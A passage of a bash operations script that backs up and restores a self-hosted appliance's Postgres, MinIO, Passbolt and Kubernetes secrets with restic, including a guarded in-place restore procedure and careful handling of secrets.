    warn "pg_dump failed — refusing to count a truncated dump as a backup."
    return 1
  fi
  # Same snapshot shape as before (stdin, postgres.dump): restore is unchanged.
  if res backup --stdin --stdin-filename postgres.dump --tag suite366 --tag postgres < "$dump"; then
    rm -f "$dump"
    return 0
  fi
  rm -f "$dump"
  warn "restic refused the database dump."
  return 1
}

backup_minio() {
  local pvc path
  pvc="$(discover_minio_pvc)"
  [[ -n "$pvc" ]] || { warn "no *-minio-pvc in ns/$NAMESPACE — skipping object storage."; return 1; }
  path="$(pvc_host_path "$pvc")" || { warn "could not resolve the host path of $pvc — skipping object storage."; return 1; }
  [[ -d "$path" ]] || { warn "$path does not exist on this node — skipping object storage."; return 1; }
  info "minio: $path (excluding .minio.sys / .rustfs.sys)"
  res backup "$path" \
    --exclude "$path/.minio.sys" --exclude "$path/.rustfs.sys" \
    --tag suite366 --tag minio || return 1
}

# The bundled Passbolt: its MariaDB (users, their public keys, every secret
# ENCRYPTED for its readers — the server never holds a readable password) and
# the keys volume (the server's OpenPGP key and the JWT key pair). The dump alone
# keeps every secret; the keys volume keeps the server's identity, without which
# each browser extension and the agent browser see a new server key and refuse
# to sign in until someone accepts it.
#
# No Passbolt deployment = nothing to do, not a failure: the box was installed
# without one (PASSBOLT_MODE=external or off) or predates chart 0.13.0.
# Same discipline as postgres: dump to a file first, keep it only when the
# dump's own trailer is there (mariadb-dump writes "-- Dump completed" last),
# never a truncated file in a valid snapshot.
dump_passbolt_db() { # dump_passbolt_db DEPLOY FILE -> 0 when FILE holds a complete dump
  local deploy="$1" out="$2" try
  for try in 1 2 3; do
    if ( umask 077; kc -n "$NAMESPACE" exec "deploy/$deploy" -- \
           sh -c 'MYSQL_PWD="$MARIADB_PASSWORD" exec mariadb-dump --single-transaction --quick -u "$MARIADB_USER" "$MARIADB_DATABASE"' \
           > "$out" ) && [[ "$(tail -n 1 "$out" 2>/dev/null)" == "-- Dump completed"* ]]
    then
      return 0
    fi
    warn "mariadb-dump (Passbolt) attempt $try/3 failed."
    [[ $try -lt 3 ]] && sleep "${PG_DUMP_RETRY_DELAY:-5}"
  done
  rm -f "$out"
  return 1
}

backup_passbolt() {
  local deploy pvc path dump="$PRIVATE_DIR/passbolt.sql.partial" rc=0
  deploy="$(discover_passbolt_db)"
  [[ -n "$deploy" ]] || return 0
  info "passbolt: mariadb-dump from deploy/$deploy"
  if dump_passbolt_db "$deploy" "$dump"; then
    res backup --stdin --stdin-filename passbolt.sql --tag suite366 --tag passbolt < "$dump" \
      || { warn "restic refused the Passbolt dump."; rc=1; }
  else
    warn "mariadb-dump failed — refusing to count a truncated Passbolt dump as a backup."
    rc=1
  fi
  rm -f "$dump"
  pvc="$(discover_passbolt_keys_pvc)"
  if [[ -z "$pvc" ]]; then
    warn "no *-passbolt-keys PVC in ns/$NAMESPACE — the Passbolt server key is NOT backed up."
    return 1
  fi
  if ! path="$(pvc_host_path "$pvc")" || [[ ! -d "$path" ]]; then
    warn "could not find the directory of $pvc on this node — the Passbolt server key is NOT backed up."
    return 1
  fi
  info "passbolt: server keys in $path"
  res backup "$path" --tag suite366 --tag passbolt || rc=1
  return "$rc"
}

backup_config() {
  # $BACKUP_DIR is excluded WHOLESALE, not file by file. The original
  # exclusions named repo.pass and the restic cache individually, and every
  # file added to that directory afterwards was silently swept into the
  # snapshot — which is how backup.env (the destination's S3 credentials in
  # clear) and .key-reveal (the repository key itself) ended up inside the
  # repository they protect, along with several hundred kubectl cache files.
  # Seen in a real snapshot on a real appliance.
  #
  # Nothing in there is worth restoring anyway: the key comes from the vault or
  # the card in the crate, the destination is a per-installation decision, and
  # state.json is regenerated by the next run. The private directory holds the
  # same secrets (that is where they moved to) and is excluded for the same reason.
  #
  # Large files are left out by SIZE, whatever directory they sit in (Nov 2026).
  # The exclusions by name cover what the install itself puts in $DATA_DIR, and
  # nothing stops anyone from putting more there: on one box a model-tuning run
  # left ~1 TiB of BF16 checkpoints in $DATA_DIR/llm-work and a benchmark ~0.5 TiB
  # of model downloads and caches in $DATA_DIR/bench. Every night they went into this
  # snapshot, and the retention kept them for weeks after they were deleted from
  # the disk. Configuration is small: the largest legitimate file measured in
  # $DATA_DIR is a ~3 MiB console binary under fleet/. A per-file cap keeps all of
  # that and refuses what no rule by name anticipated. cache/ (vLLM, FlashInfer
  # and Triton JIT caches, rebuilt on demand) is excluded by name.
  local max_mb="$BACKUP_CONFIG_MAX_FILE_MB"
  if ! [[ "$max_mb" =~ ^[1-9][0-9]{0,5}$ ]]; then
    warn "BACKUP_CONFIG_MAX_FILE_MB='$max_mb' is not a size in MiB — using 32."
    max_mb=32
  fi
  report_large_config_files "$max_mb" || true
  info "config: $DATA_DIR (excluding models/, cache/, bin/, the two backup directories and files over ${max_mb} MiB)"
  res backup "$DATA_DIR" \
    --exclude "$DATA_DIR/models" \
    --exclude "$DATA_DIR/cache" \
    --exclude "$BACKUP_DIR" \
    --exclude "$PRIVATE_DIR" \
    --exclude "$DATA_DIR/bin" \
    --exclude-larger-than "${max_mb}M" \
    --tag suite366 --tag config || return 1
}

# A file left out by the size cap must not look as if it were backed up: name
# the largest ones in the run's log. Same exclusions as backup_config; restic's
# `--exclude-larger-than NM` means "more than N MiB", hence find's `-size +Nc`.
report_large_config_files() { # report_large_config_files MAX_MB
  local max_bytes=$(( $1 * 1048576 )) list n total
  list="$(find "$DATA_DIR" \
      \( -path "$DATA_DIR/models" -o -path "$DATA_DIR/cache" -o -path "$DATA_DIR/bin" \
         -o -path "$BACKUP_DIR" -o -path "$PRIVATE_DIR" \) -prune \
      -o -type f -size +"${max_bytes}c" -printf '%s\t%p\n' 2>/dev/null | sort -rn)" || true
  [[ -n "$list" ]] || return 0
  n="$(printf '%s\n' "$list" | wc -l)"
  total="$(printf '%s\n' "$list" | awk -F'\t' '{ s += $1 } END { printf "%.1f", s / 1073741824 }')"
  warn "config: $n file(s) over $1 MiB in $DATA_DIR are NOT backed up (${total} GiB). Largest:"
  printf '%s\n' "$list" | awk -F'\t' 'NR <= 5 { printf "      %10.1f MiB  %s\n", $1 / 1048576, $2 }'
}

# AUTH_SECRET lives here. See the header.
backup_secrets() {
  local app_secret ca_secret rc=0
  app_secret="$(kc -n "$NAMESPACE" get secret -o name 2>/dev/null \
    | sed -n 's|^secret/||p' | grep '^secret-' | head -1)"
  if [[ -n "$app_secret" ]]; then
    info "secrets: $app_secret (carries AUTH_SECRET)"
    kc -n "$NAMESPACE" get secret "$app_secret" -o yaml \
      | res backup --stdin --stdin-filename app-secret.yaml --tag suite366 --tag secrets || rc=1
  else
    warn "no secret-* found in ns/$NAMESPACE — a restore will NOT be able to keep AUTH_SECRET."
    rc=1
  fi
  # The local CA's PRIVATE key. Without it a rebuilt box gets a new CA and every
  # client machine has to be re-trusted by hand.
  if kc -n cert-manager get secret suite366-local-ca >/dev/null 2>&1; then
    info "secrets: cert-manager/suite366-local-ca (CA private key)"
    kc -n cert-manager get secret suite366-local-ca -o yaml \
      | res backup --stdin --stdin-filename local-ca-secret.yaml --tag suite366 --tag secrets || rc=1
  fi
  return "$rc"
}

# --- modes --------------------------------------------------------------------
do_init() {
  require_restic
  configured || die "no destination configured: set BACKUP_REPO in $BACKUP_ENV."
  restic_env
  if res snapshots >/dev/null 2>&1; then
    info "repository already initialised: $(redact_repo "$BACKUP_REPO")"
    return 0
  fi
  log "Initialising the restic repository"
  res init || die "restic init failed — check the destination and its credentials."
  info "initialised: $(redact_repo "$BACKUP_REPO")"
}

do_test() {
  require_restic
  load_previous_state
  if ! configured; then
    write_state_json
    die "no destination configured: set BACKUP_REPO in $BACKUP_ENV."
  fi
  restic_env
  log "Testing the destination"
  if res snapshots --json >/dev/null 2>&1; then
    info "reachable, repository readable: $(redact_repo "$BACKUP_REPO")"
    write_state_json
    return 0
  fi
  if res cat config >/dev/null 2>&1; then
    info "reachable, but no snapshots yet."
    write_state_json
    return 0
  fi
  STATE_ERROR="destination unreachable, or no repository there yet"
  write_state_json
  die "cannot read $(redact_repo "$BACKUP_REPO").
    Either nothing has initialised a repository there yet (run: $0 init), or the
    destination is unreachable, or the credentials or the repository key are wrong."
}

collect_snapshots() {
  local raw
  raw="$(res snapshots --json 2>/dev/null || true)"
  [[ -n "$raw" ]] || { STATE_SNAPSHOTS="[]"; return 0; }
  # Reduced to what a UI shows, with no jq dependency (not guaranteed on DGX OS):
  # id, time and tags per snapshot, newest last as restic prints them.
  STATE_SNAPSHOTS="$(printf '%s' "$raw" | python3 -c '
import json,sys
try: snaps = json.load(sys.stdin)
except Exception: snaps = []
out = [{"id": s.get("short_id",""), "time": s.get("time",""),
        "tags": [t for t in s.get("tags",[]) if t != "suite366"]}
       for s in snaps]
print(json.dumps(out[-40:], indent=2))
' 2>/dev/null || printf '[]')"
}

do_run() {
  ensure_backup_dir
  # Order matters: an appliance that has the agent but no destination is not
  # broken, it is unconfigured, and it must be able to say so even with no
  # restic on disk — which is exactly the state update.sh's converge_backup
  # leaves a box that never had a backup layer.
  if ! configured; then
    # Deliberately exit 0: an unconfigured appliance has nothing to do, and a
    # timer that goes red every night on purpose is a timer nobody reads.
    STATE_STATUS="unconfigured"
    STATE_ERROR="$(unconfigured_reason)"
    write_state_json
    warn "backup not configured ($(unconfigured_reason)) — nothing to do."
    return 0
  fi
  # Configured but unable to run: that IS broken, and it has to reach the UI.
  # A missing restic used to only ever be a message on someone's terminal.
  if [[ ! -x "$RESTIC_BIN" ]]; then
    STATE_STATUS="error"
    STATE_ERROR="restic missing at $RESTIC_BIN"
    STATE_FINISHED="$(now_utc)"
    write_state_json
    die "restic not found at $RESTIC_BIN (re-run install.sh, or apply an offline package)."
  fi
  # One run at a time. The timer and an operator running this by hand would
  # otherwise fight over the repository lock, which restic resolves by making
  # one of them wait for a stale lock timeout.
  exec 9>"$LOCK_FILE"
  if ! flock -n 9; then
    # A key rotation holds the lock for as long as it copies — hours on a large
    # repository. Not a failure: it ends with a full backup of its own.
    if [[ "$ROT_STATUS" == "running" ]]; then
      warn "a key rotation is copying the repository — this run is skipped."
      return 0
    fi
    die "another backup run holds $LOCK_FILE."
  fi

  restic_env
  STATE_STARTED="$(now_utc)"; STATE_STATUS="running"; STATE_ERROR=""
  write_state_json

  log "Backup -> $(redact_repo "$BACKUP_REPO")"
  res snapshots >/dev/null 2>&1 || do_init

  run_components

  collect_snapshots
  STATE_REPO_SIZE="$(res stats --mode raw-data 2>/dev/null | sed -n 's/.*Total Size: *//p' | head -1)"
  STATE_FINISHED="$(now_utc)"
  local rc=0
  if (( ${#RUN_FAILED[@]} )); then
    # Partial is NOT success. A run that saved the database but lost the
    # secrets restores into an unreadable app, so it must not report green.
    STATE_STATUS="partial"
    STATE_ERROR="failed: ${RUN_FAILED[*]}"
    write_state_json
    warn "backup incomplete — failed: ${RUN_FAILED[*]}"
    rc=1
  else
    STATE_STATUS="success"
    write_state_json
    log "Backup complete (${STATE_REPO_SIZE:-size unknown})"
  fi
  # A rotation whose old repository could not be destroyed at confirmation
  # (destination unreachable at that moment) is retried here, every night,
  # until it is gone.
  if [[ "$ROT_STATUS" == "failed" && "$ROT_STEP" == "deleting_old" ]]; then
    delete_old_repository || true
  fi
  return "$rc"
}

# The snapshots a run writes, in order. Shared by the nightly run and by the
# key rotation's proof run; RUN_FAILED names what did not make it.
RUN_FAILED=()
run_components() {
  RUN_FAILED=()
  backup_postgres || RUN_FAILED+=("postgres")
  backup_minio    || RUN_FAILED+=("minio")
  backup_passbolt || RUN_FAILED+=("passbolt")
  backup_config   || RUN_FAILED+=("config")
  backup_secrets  || RUN_FAILED+=("secrets")
  do_prune_inner  || RUN_FAILED+=("prune")
}

do_prune_inner() {
  info "retention: keep ${BACKUP_KEEP_DAILY}d / ${BACKUP_KEEP_WEEKLY}w / ${BACKUP_KEEP_MONTHLY}m"
  res forget --tag suite366 \
    --keep-daily "$BACKUP_KEEP_DAILY" \
    --keep-weekly "$BACKUP_KEEP_WEEKLY" \
    --keep-monthly "$BACKUP_KEEP_MONTHLY" \
    --prune >/dev/null || return 1
}

do_prune() {
  require_restic
  configured || die "no destination configured."
  restic_env
  log "Applying retention"
  do_prune_inner || die "restic forget/prune failed."
  collect_snapshots
  load_previous_state
  write_state_json
}

do_snapshots() {
  require_restic
  configured || die "no destination configured."
  restic_env
  res snapshots --tag suite366
}

# Two restore paths, and the difference matters.
#
#   restore --target DIR   extracts. Touches nothing on this appliance. This is
#                          the right first move in almost every real incident:
#                          get the bytes somewhere safe, look at them, then
#                          decide.
#   restore --in-place     rebuilds THIS appliance from a snapshot. Destructive,
#                          ordered, and guarded — see do_restore_in_place.
do_restore() {
  require_restic
  configured || die "no destination configured."
  local snap="latest" target="" in_place=0 assume_yes=0 force=0 dry=0
  shift || true
  while (( $# )); do
    case "$1" in
      --snapshot) snap="${2:-}"; shift 2 ;;
      --target)   target="${2:-}"; shift 2 ;;
      --in-place) in_place=1; shift ;;
      --dry-run)  dry=1; shift ;;
      --yes)      assume_yes=1; shift ;;
      --force)    force=1; shift ;;
      *) die "unknown argument '$1' (use: restore [--snapshot ID] --target DIR | --in-place [--dry-run] [--yes] [--force])" ;;
    esac
  done

  if (( in_place )); then
    [[ -z "$target" ]] || die "--target and --in-place are mutually exclusive."
    do_restore_in_place "$snap" "$assume_yes" "$force" "$dry"
    return
  fi

  [[ -n "$target" ]] || die "restore needs --target DIR (an EMPTY directory to extract into), or --in-place."
  [[ -e "$target" && -n "$(ls -A "$target" 2>/dev/null)" ]] \
    && die "$target is not empty — extract into a fresh directory."
  mkdir -p "$target"; chmod 0700 "$target"
  restic_env
  log "Extracting snapshot '$snap' into $target"
  res restore "$snap" --target "$target" || die "restic restore failed."
  cat <<EOF

$(printf "${c_b}Extracted. Nothing on this appliance has been modified.${c_0}")

  To rebuild this appliance from the same snapshot:
    sudo $DATA_DIR/backup.sh restore --in-place --snapshot $snap

  To do it by hand instead, the order is not negotiable — see docs/restore.md:
    1. patch AUTH_SECRET from $target/…/app-secret.yaml into secret-<app>
       BEFORE loading any data, or every encrypted column in the database
       becomes unreadable while appearing to restore fine;
    2. pg_restore the dump into the fresh database;
    3. copy the MinIO objects back with MinIO stopped, leaving .minio.sys / .rustfs.sys alone;
    4. restore values.yaml / llm/.env / the CA secret, then restart the app;
    5. verify POSITIVELY: open a document AND make one LLM call with a stored
       provider key. A box that merely boots proves nothing about step 1.
    6. bundled Passbolt, if the box had one: passbolt.sql back into its MariaDB
       and the keys directory into its PVC, Passbolt stopped (docs/restore.md).
EOF
}

# --- in-place restore -----------------------------------------------------------
# The order below is the whole design, and every step is placed where it is
# because putting it elsewhere breaks something quietly:
#
#   1. extract everything first. A restore that discovers a truncated dump
#      halfway through has already stopped the app.
#   2. take a pre-restore snapshot of what is here NOW. This is the only thing
#      that makes the operation reversible, and it costs seconds.
#   3. scale the app to 0 BEFORE touching data: a running app writing to a
#      database that is being reloaded produces a mixture of both.
#   4. patch AUTH_SECRET (and any legacy key the source box carried) BEFORE the
#      data lands. Get this wrong and Postgres restores perfectly while every
#      encrypted column — provider API keys, OAuth tokens — is permanently
#      unreadable, with no error anywhere. suite-366's encryption.ts derives its
#      AES key from AUTH_SECRET, and falls back to NEXTAUTH_SECRET /
#      ENCRYPTION_KEY on decrypt, so all three are carried when present.
#   5. pg_restore.
#   6. MinIO objects, with MinIO stopped, .minio.sys / .rustfs.sys left alone — that directory
#      holds the FRESH install's root credentials, and overwriting it locks you
#      out of the data you just restored.
#   7. scale back up and prove it works.
#
# NOT restored, deliberately: POSTGRES_PASSWORD / DATABASE_URL / MINIO_* (the
# fresh install generated its own and the dump is logical, so carrying the old
# ones over breaks a working stack), values.yaml (the rebuilt box may legitimately
# have different hostnames — it is extracted for reference instead) and the local
# CA (restoring it is a deliberate choice, documented in docs/restore.md).
#
# ⚠️ HONEST STATUS: exercised against stubs and against a real restic repository,
# but NOT yet against a live appliance — doing so means destroying a running
# customer box. Read docs/restore.md before using it in an incident, and prefer
# `--target` plus the manual sequence if you have never run this before.
do_restore_in_place() { # do_restore_in_place SNAP ASSUME_YES FORCE DRY
  local snap="$1" assume_yes="$2" force="$3" dry="$4"
  # mktemp, not just a timestamp: two restores started in the same second would
  # otherwise share a directory, and the second would happily find the first
  # one's extracted dump — silently restoring the wrong snapshot. In the private
  # directory: what lands here is the database and the app secret in clear, and
  # the pod had write access to where it used to be staged.
  local stage
  stage="$(mktemp -d "$PRIVATE_DIR/restore-$(date -u '+%Y%m%dT%H%M%SZ')-XXXXXX")"

  have flock || die "flock required."
  exec 9>"$LOCK_FILE"
  flock -n 9 || die "a backup run holds $LOCK_FILE — wait for it to finish."

  local pg_deploy minio_pvc minio_path app_secret app_deploy minio_deploy
  pg_deploy="$(discover_pg)"
  [[ -n "$pg_deploy" ]] || die "no *-postgres deployment in ns/$NAMESPACE — is the chart installed?"
  minio_pvc="$(discover_minio_pvc)" || true
  [[ -n "$minio_pvc" ]] && minio_path="$(pvc_host_path "$minio_pvc" || true)"
  app_secret="$(kc -n "$NAMESPACE" get secret -o name 2>/dev/null \
    | sed -n 's|^secret/||p' | grep '^secret-' | head -1)"
  [[ -n "$app_secret" ]] || die "no secret-* in ns/$NAMESPACE — refusing: AUTH_SECRET could not be patched."
  app_deploy="$(kc -n "$NAMESPACE" get deploy -o name 2>/dev/null \
    | sed -n 's|^deployment.apps/||p' | grep -v -- '-postgres$\|-minio$\|-redis$\|-onlyoffice$\|-livekit$\|-passbolt$\|-passbolt-mariadb$' | head -1)"
  minio_deploy="$(kc -n "$NAMESPACE" get deploy -o name 2>/dev/null \
    | sed -n 's|^deployment.apps/||p' | grep -- '-minio$' | head -1)"

  cat <<EOF

$(printf "${c_r}────────────────────────────────────────────────────────────────${c_0}")
$(printf "${c_b} IN-PLACE RESTORE — this OVERWRITES live data on this appliance${c_0}")
$(printf "${c_r}────────────────────────────────────────────────────────────────${c_0}")

  snapshot     : $snap
  repository   : $(redact_repo "$BACKUP_REPO")
  namespace    : $NAMESPACE

  will be REPLACED:
    database   : deploy/$pg_deploy (dropped and reloaded from the dump)
    objects    : ${minio_path:-<no minio pvc found — objects NOT restored>}
    AUTH_SECRET: $app_secret (patched from the snapshot, before the data)
    AI key     : "AIProvider".config->>'apiKey' (realigned onto THIS box's
                 llm/.env — the dump carries the key that was current when it
                 was taken, and no LLM call would work with it)

  will be STOPPED during the restore:
    ${app_deploy:-<no app deployment found>}${minio_deploy:+, $minio_deploy}

  NOT touched: values.yaml, the local CA, models/, this repository's key,
  the bundled Passbolt (restored by hand: docs/restore.md, "Passbolt").
  A pre-restore snapshot of the CURRENT database and secrets is taken first.

EOF

  if (( dry )); then
    warn "--dry-run: stopping here. Nothing has been changed."
    return 0
  fi

  # A populated database is the case where this command destroys real work. The
  # expected use is a REBUILT box whose database is empty; anything else needs
  # to be said out loud.
  local rows
  rows="$(pg_exec "$pg_deploy" 'psql -tAq -U "$POSTGRES_USER" -d "$POSTGRES_DB" -c "select count(*) from information_schema.tables where table_schema='"'"'public'"'"'"' 2>/dev/null | tr -d '[:space:]' || true)"
  if [[ "${rows:-0}" =~ ^[0-9]+$ ]] && (( rows > 0 )) && (( ! force )); then
    die "the target database already has $rows table(s) — this is not a fresh box.
    Restoring would destroy whatever is in it. Re-run with --force if that is
    genuinely what you want, after taking your own copy."
  fi

  if (( ! assume_yes )); then
    tty_usable || die "no TTY and no --yes: refusing to overwrite live data unattended."
    local ack=""
    read -r -p " Type RESTORE to proceed: " ack </dev/tty || true
    [[ "$ack" == "RESTORE" ]] || die "not confirmed — nothing was changed."
  fi

  restic_env

  # --- 1. extract ---------------------------------------------------------------
  chmod 0700 "$stage"
  log "1/8  Extracting snapshot '$snap'"
  res restore "$snap" --target "$stage" || die "restic restore failed — nothing was changed."
  local dump secret_yaml
  dump="$(find "$stage" -name postgres.dump -type f | head -1)"
  secret_yaml="$(find "$stage" -name app-secret.yaml -type f | head -1)"
  [[ -s "$dump" ]] || die "the snapshot carries no postgres.dump — nothing was changed."
  [[ -s "$secret_yaml" ]] || die "the snapshot carries no app-secret.yaml, so AUTH_SECRET cannot be
    carried over. Restoring the data without it would produce a database whose
    encrypted columns are permanently unreadable. Nothing was changed."
  # A dump that was truncated at backup time is unusable, and finding that out
  # after dropping the live database is the worst possible moment.
  #
  # Three outcomes, not two, because "pg_restore said no" and "pg_restore could
  # not run" must not be treated alike: the first is a definitive refusal, the
  # second is an unknown. pg_restore is NOT on the appliance host — verified on
  # a real one, where the original host-side guard silently skipped itself and
  # the check that mattered never ran at all. The postgres pod has it.
  case "$(preflight_dump "$dump" "$pg_deploy")" in
    ok)  info "the extracted dump reads as a valid pg_dump archive." ;;
    bad) die "the extracted dump is not a readable pg_dump archive — nothing was changed." ;;
    *)
      [[ "$(head -c 5 "$dump")" == "PGDMP" ]] \
        || die "the extracted dump is not a pg_dump archive at all — nothing was changed."
      warn "pg_restore is available neither in the postgres pod nor on this host."
      warn "  The dump has the right magic bytes but has NOT been verified as"
      warn "  complete. Continuing; verify the restore especially carefully."
      ;;
  esac
  info "extracted to $stage"

  # --- 2. reversibility ---------------------------------------------------------
  log "2/8  Snapshotting the CURRENT state first (tag pre-restore)"
  kc -n "$NAMESPACE" get secret "$app_secret" -o yaml \
    | res backup --stdin --stdin-filename pre-restore-app-secret.yaml \
        --tag suite366 --tag pre-restore >/dev/null \
    || warn "could not snapshot the current secret — continuing, but this restore is now one-way."
  # Through a file, like the nightly dump (see dump_postgres).
  local pre_dump="$PRIVATE_DIR/pre-restore-postgres.dump.partial"
  if dump_postgres "$pg_deploy" "$pre_dump" \
     && res backup --stdin --stdin-filename pre-restore-postgres.dump \
          --tag suite366 --tag pre-restore < "$pre_dump" >/dev/null
  then info "pre-restore snapshot stored."
  else warn "could not dump the current database — continuing, but this restore is now one-way."
  fi
  rm -f "$pre_dump"

  # --- 3. stop the writers ------------------------------------------------------
  log "3/8  Stopping the app"
  [[ -n "$app_deploy" ]] && kc -n "$NAMESPACE" scale "deploy/$app_deploy" --replicas=0 >/dev/null 2>&1
  [[ -n "$app_deploy" ]] && kc -n "$NAMESPACE" rollout status "deploy/$app_deploy" --timeout=120s >/dev/null 2>&1
  info "${app_deploy:-app} scaled to 0"

  # --- 4. AUTH_SECRET, BEFORE the data ------------------------------------------
  log "4/8  Carrying AUTH_SECRET over (before the data — see the header)"
  # The patch body goes through a 0600 file in the private directory, not
  # `-p '{…}'`: an argv is readable by every process on the host for as long
  # as kubectl runs, and this one carries the key that decrypts every
  # organisation's stored credentials.
  local k patched=0 patch_file
  patch_file="$(mktemp "$PRIVATE_DIR/patch.XXXXXX")"
  for k in AUTH_SECRET NEXTAUTH_SECRET ENCRYPTION_KEY; do
    local v
    v="$(sed -n "s/^  $k: //p" "$secret_yaml" | head -1 | tr -d '[:space:]')"
    [[ -n "$v" ]] || continue
    # A Secret's data values are base64; anything else is not a secret this
    # agent snapshotted, and it would land verbatim inside a JSON document.
    [[ "$v" =~ ^[A-Za-z0-9+/=]+$ ]] \
      || { rm -f "$patch_file"; die "$k in the snapshot's secret is not base64 — STOPPING before the data lands."; }
    printf '{"data":{"%s":"%s"}}\n' "$k" "$v" > "$patch_file"
    kc -n "$NAMESPACE" patch secret "$app_secret" --type merge \
      --patch-file "$patch_file" >/dev/null \
      || { rm -f "$patch_file"; die "could not patch $k into $app_secret — STOPPING before the data lands."; }
    info "$k restored"
    patched=$((patched+1))
  done
  rm -f "$patch_file"
  (( patched > 0 )) || die "the snapshot's secret carries no AUTH_SECRET — STOPPING before the data lands."

  # --- 5. database ----------------------------------------------------------------
  log "5/8  Reloading the database"
  # --clean --if-exists so a rebuilt-but-migrated schema is replaced rather than
  # collided with; the dump is logical, so the fresh install's own password and
  # role stay in force.
  if kc -n "$NAMESPACE" exec -i "deploy/$pg_deploy" -- \
       sh -c 'PGPASSWORD="$POSTGRES_PASSWORD" pg_restore -U "$POSTGRES_USER" -d "$POSTGRES_DB" --clean --if-exists --no-owner --no-privileges' \
       < "$dump"
  then info "database reloaded"
  else warn "pg_restore reported errors — review them before declaring this restore good."
  fi

  # --- 6. the key the restored database carries ---------------------------------
  # The dump holds the vLLM provider key that was current when it was TAKEN,
  # while values.yaml and llm/.env are explicitly NOT restored — so the row and
  # the containers now disagree, and every LLM call would 401. The app is still
  # at 0 replicas from step 3, so this lands before anything can read it.
  # An app >= 1.19.0 keeps no such row (it reads its env, and migrates a row an
  # older dump brings back away at boot): only the env key is checked then.
  if app_has_local_provider; then
    log "6/8  Checking the vLLM key the app holds (no database row since app 1.19.0)"
  else
    log "6/8  Realigning the stored vLLM provider key (the dump carries the old one)"
  fi
  reconcile_and_check_vllm_db 1

  # --- 6. objects -------------------------------------------------------------------
  if [[ -n "${minio_path:-}" && -d "$minio_path" ]]; then
    log "7/8  Restoring objects into $minio_path"
    local src
    src="$(find "$stage" -type d -name "$(basename "$minio_path")" | head -1)"
    if [[ -n "$src" && -d "$src" ]]; then
      [[ -n "$minio_deploy" ]] && kc -n "$NAMESPACE" scale "deploy/$minio_deploy" --replicas=0 >/dev/null 2>&1
      [[ -n "$minio_deploy" ]] && kc -n "$NAMESPACE" rollout status "deploy/$minio_deploy" --timeout=120s >/dev/null 2>&1
      # --exclude .minio.sys / .rustfs.sys: that directory holds THIS
      # install's root credentials, IAM and disk identity. Overwriting it locks
      # you out of the very objects being restored.
      if have rsync; then
        rsync -a --exclude '.minio.sys' --exclude '.rustfs.sys' "$src"/ "$minio_path"/ \
          || warn "rsync reported errors while restoring objects."
      else
        ( cd "$src" && find . -mindepth 1 -maxdepth 1 ! -name '.minio.sys' ! -name '.rustfs.sys' -exec cp -a {} "$minio_path"/ \; ) \
          || warn "copy reported errors while restoring objects."
      fi
      [[ -n "$minio_deploy" ]] && kc -n "$NAMESPACE" scale "deploy/$minio_deploy" --replicas=1 >/dev/null 2>&1
      info "objects restored (.minio.sys / .rustfs.sys left untouched)"
    else
      warn "the snapshot carries no object directory matching $(basename "$minio_path") — objects NOT restored."
    fi
  else
    log "7/8  No MinIO PVC resolved — skipping objects"
  fi

  # --- 7. back up, and prove it -----------------------------------------------------
  log "8/8  Restarting the app"
  if [[ -n "$app_deploy" ]]; then
    kc -n "$NAMESPACE" scale "deploy/$app_deploy" --replicas=1 >/dev/null 2>&1
    if kc -n "$NAMESPACE" rollout status "deploy/$app_deploy" --timeout=300s >/dev/null 2>&1; then
      info "$app_deploy is Ready"
    else
      warn "$app_deploy did not become Ready within 5 minutes — check its logs."
    fi
  fi

  cat <<EOF

$(printf "${c_b}Restore finished.${c_0}") Staged copy kept at $stage
  (it holds the extracted secret — delete it once you are done: rm -rf $stage)

$(printf "${c_y}It is not done until you have verified it POSITIVELY:${c_0}")
  • open a document — proves the objects and the database agree;
  • make one LLM call — the stored provider key was realigned automatically in
    step 6/8, so a 401 here means something else and is worth reporting;
  • exercise one `enc:`-prefixed secret — an SSO sign-in, a bot integration or
    an agent connector. THAT is what proves AUTH_SECRET was carried over: the
    provider key above is stored in CLEAR ("AIProvider".config is plain jsonb),
    so an LLM call has never proven anything about it. A box that merely boots,
    and a user who merely logs in, prove nothing either.

  If this went wrong, the state from before is in the repository:
    $DATA_DIR/backup.sh snapshots        # look for the 'pre-restore' tag
EOF
}

# ok | bad | unavailable — see the caller for why the third value exists.
preflight_dump() { # preflight_dump DUMP PG_DEPLOY
  local dump="$1" deploy="$2"
  if kc -n "$NAMESPACE" exec "deploy/$deploy" -- sh -c 'command -v pg_restore >/dev/null 2>&1' >/dev/null 2>&1; then
    if kc -n "$NAMESPACE" exec -i "deploy/$deploy" -- \
         sh -c 'cat > /tmp/.preflight.dump; pg_restore --list /tmp/.preflight.dump >/dev/null 2>&1; rc=$?; rm -f /tmp/.preflight.dump; exit $rc' \
         < "$dump" >/dev/null 2>&1
    then printf 'ok'; else printf 'bad'; fi
    return 0
  fi
  if have pg_restore; then
    pg_restore --list "$dump" >/dev/null 2>&1 && printf 'ok' || printf 'bad'
    return 0
  fi
  printf 'unavailable'
}

# Run a command inside the postgres pod. Kept separate because the in-place
# restore probes the database before it is allowed to touch it.
pg_exec() { # pg_exec DEPLOY SHELL_COMMAND
  kc -n "$NAMESPACE" exec "deploy/$1" -- sh -c "$2" 2>/dev/null
}

# >>> SHARED vllm-db BLOCK — duplicated VERBATIM into update.sh and backup.sh
# (they are fetched and run standalone and must not depend on lib/ being
# present: backup.sh:109-111). Re-sync with tools/sync-vllm-db-block.sh;
# tools/test-vllm-db.sh FAILS if the three copies drift.
# Every function here is extracted by that test with
# `sed -n "/^name() {/,/^}/p"`, so: no one-liner bodies, and no line inside a
# body may start with `}` at column 0. >>>

# The key and the URL are interpolated into a statement run as the database
# owner, so both are WHITELISTED rather than escaped — "it looks harmless" is
# not a security property (backup.sh:898-900 makes the same argument about
# repository strings). lib/preflight.sh:469 draws `sk-` + 32 base62 chars, but
# :467 parses a re-run's key out of values.yaml with `sk-[^"]*`, which a
# hand-edited file could turn into anything: assert the shape, never assume it.
vllm_key_sane() { # vllm_key_sane KEY
  [[ "$1" =~ ^[A-Za-z0-9._-]{8,200}$ ]]
}

# `_` is deliberately absent from the host class: this string also becomes the
# left side of a SQL LIKE, where `_` and `%` are wildcards. The port is
# REQUIRED — vllm_row_scope derives the LIKE prefix by stripping `:<port>/v1`,
# and a portless URL would yield the far too broad `http:%`.
vllm_url_sane() { # vllm_url_sane URL
  [[ "$1" =~ ^https?://[0-9A-Za-z.-]+:[0-9]{2,5}/v1$ ]]
}

# The rows that are aimed at THIS box, and nothing else: the app's own seed by
# name, a seed that carries no baseUrl at all, or a row already pointing here.
vllm_row_scope() { # vllm_row_scope URL -> SQL predicate
  local prefix="${1%:*}:"
